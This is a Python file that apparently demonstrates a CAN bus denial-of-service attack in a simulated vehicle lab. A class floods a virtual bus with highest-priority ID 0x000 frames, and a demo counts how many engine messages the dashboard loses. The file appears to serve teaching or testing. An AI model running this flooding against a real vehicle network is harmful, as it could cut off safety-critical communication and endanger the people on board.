import time
import can

FLOOD_ID = 0x000  # lowest possible ID = highest possible priority


class DosFlooder:
    """Floods the bus with a high-priority, meaningless message to starve real traffic."""

    def __init__(self, channel="vcan0"):
        self.bus = can.Bus(interface="virtual", channel=channel)
        self._running = False

    def flood(self, duration=2):
        print(f"[dos] flooding bus with ID=0x{FLOOD_ID:03X} for {duration}s...")
        sent = 0
        end = time.time() + duration
        while time.time() < end:
            msg = can.Message(arbitration_id=FLOOD_ID, data=[0xFF] * 8, is_extended_id=False)
            self.bus.send(msg)
            sent += 1
        print(f"[dos] sent {sent} flood frames")

    def shutdown(self):
        self.bus.shutdown()


def run_dos_demo():
    from ecus.dashboard import DashboardECU
    from ecus.engine import EngineECU

    engine = EngineECU()
    dashboard = DashboardECU()
    engine.start()
    dashboard.start()

    time.sleep(1)
    print(f"Dashboard BEFORE flood: {dashboard.status_line()}")
    before_count = dashboard.frame_count

    flooder = DosFlooder()
    flooder.flood(duration=2)
    flooder.shutdown()

    time.sleep(0.5)
    after_count = dashboard.frame_count
    print(f"Dashboard AFTER flood:  {dashboard.status_line()}")
    print(f"Legitimate frames received DURING the 2s flood window: {after_count - before_count}")
    print("(compare this to how many Engine frames should normally arrive in 2s: about 20)")

    engine.stop()
    dashboard.stop()